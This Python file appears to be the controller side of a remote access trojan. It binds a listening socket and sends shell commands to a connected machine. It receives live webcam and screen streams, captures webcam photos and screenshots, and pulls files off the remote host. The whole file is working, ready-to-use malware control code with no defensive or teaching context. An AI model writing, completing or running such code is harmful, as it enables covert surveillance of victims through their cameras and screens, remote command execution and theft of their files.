import socket
import sys
import struct
import pickle
import cv2
import numpy as np
 
def connect():
   host="" 
   port=1235
   s=socket.socket()
   s.bind((host,port))
   print(f"Binding On Port {port}")
   s.listen(1)
   conn,address=s.accept()
   print(f"The Connection has Been Established with {address[0]} {address[1]}")
   return (conn,s)


def choice(conn):
   choice=input(" CMD OR PS = ")
   conn.sendall(str.encode(choice,"utf-8"))





def recv_all(conn, count):
    """Ensure exactly 'count' bytes are received from the socket."""
    buf = b''
    while count:
        newbuf = conn.recv(min(count, 4096))
        if not newbuf:
            return None
        buf += newbuf
        count -= len(newbuf)
    return buf

# ---------------- Webcam Stream Receiver ---------------- #
def receive_webcam_stream(conn, title="Webcam Stream"):
    print(f"[+] Receiving {title}. Press 'q' to stop.")
    cv2.namedWindow(title, cv2.WINDOW_NORMAL)

    try:
        while True:
            # 1. Read 8-byte frame size
            header = recv_all(conn, 8)
            if not header:
                print("[!] Stream ended or header missing")
                break

            frame_size = struct.unpack(">Q", header)[0]

            # 2. Sanity check frame size
            if frame_size > 10_000_000:  # 10 MB max
                print("[!] Frame too large, skipping")
                conn.recv(frame_size)
                continue

            # 3. Read frame bytes
            frame_data = recv_all(conn, frame_size)
            if not frame_data:
                break

            # 4. Decode JPEG to OpenCV image
            nparr = np.frombuffer(frame_data, np.uint8)
            frame = cv2.imdecode(nparr, cv2.IMREAD_COLOR)
            if frame is not None:
                cv2.imshow(title, frame)

            # 5. Exit if 'q' is pressed
            if cv2.waitKey(1) & 0xFF == ord('q'):
                break

    except Exception as e:
        print(f"[!] Webcam stream error: {e}")
    finally:
        cv2.destroyAllWindows()
        print("[*] Webcam stream stopped")
   

def webcam_pic(conn,cmd):
    filename = str(cmd[10:])+".png"
    with open(filename,"wb") as file:
       data = conn.recv(1024)
       file.write(data)
       while not ("Sended" in str(data)):
           data=conn.recv(1024)
           file.write(data)
       file.close()
    print(f"WebCam Captured as : {filename}")
    
def ss(conn,cmd):
    filename = str(cmd[3:])+".png"
    with open(filename,"wb") as file:
        data=conn.recv(1024)
        file.write(data)
        while not ("Sended" in str(data)):
            data=conn.recv(1024)
            file.write(data)
        file.close()
        print(f"Screenshot Captured as : {filename}")



def receive_stream(conn, title):

    print(f"[+] Receiving {title}. Press ESC to stop.")

    data = b""
    payload_size = struct.calcsize("Q")

    conn.settimeout(1.0)  # 🔑 CRITICAL FIX

    cv2.namedWindow(title, cv2.WINDOW_NORMAL)
    cv2.startWindowThread()  # 🔑 WINDOWS FIX

    while True:
        try:
            while len(data) < payload_size:
                packet = conn.recv(4096)
                if not packet:
                    return
                data += packet

            packed_size = data[:payload_size]
            data = data[payload_size:]
            frame_size = struct.unpack("Q", packed_size)[0]

            while len(data) < frame_size:
                data += conn.recv(4096)

            frame_data = data[:frame_size]
            data = data[frame_size:]

            buffer = pickle.loads(frame_data)
            frame = cv2.imdecode(buffer, cv2.IMREAD_COLOR)

            if frame is not None:
                cv2.imshow(title, frame)

        except socket.timeout:
            pass  # 👈 allows UI to refresh

        # 🔑 UI LOOP (ALWAYS RUNS)
        if cv2.waitKey(1) & 0xFF == 27:
            print("[*] Stream stopped")
            break

    cv2.destroyAllWindows()


def download(conn,data):#For files   
    filename=str(data[9:]).strip()
    with open(filename,"wb") as file:       
        while True:           
            data=conn.recv(1024)
            if (b"hmmn" in data):
                file.write(data[:-4])
                break
            file.write(data)



def main():
    conn, s = connect()
    choice(conn)
    while True:
        try:
            cmd = input(f"\nShell> ").strip()
            if not cmd: continue # Don't send empty strings

            if cmd == 'exit':
                conn.close()
                s.close()
                sys.exit()

            # Send command to client
            conn.sendall(str.encode(cmd))

            if "screen-live" in cmd :
                receive_stream(conn, "Screen Stream")
            if "webcam-live" in cmd :
                receive_webcam_stream(conn, "Webcam Stream")
                continue
            elif cmd[:10]=="webcam-pic" :
                webcam_pic(conn, cmd)
            elif "ss" in cmd:
                ss(conn, cmd)
            elif cmd[:8]=="download":
                download(conn, cmd)
            else:
                # Set a timeout so the server doesn't hang forever if client fails
                conn.settimeout(20.0) 
                client_response = str(conn.recv(32000), "utf-8")
                print(client_response, end="")
                
        except socket.timeout:
            print("\n[!] Command timed out or no response.")
        except Exception as e:
            print(f"\n[!] Connection Error: {e}")
            break # Exit the loop if the actual socket breaks


main()
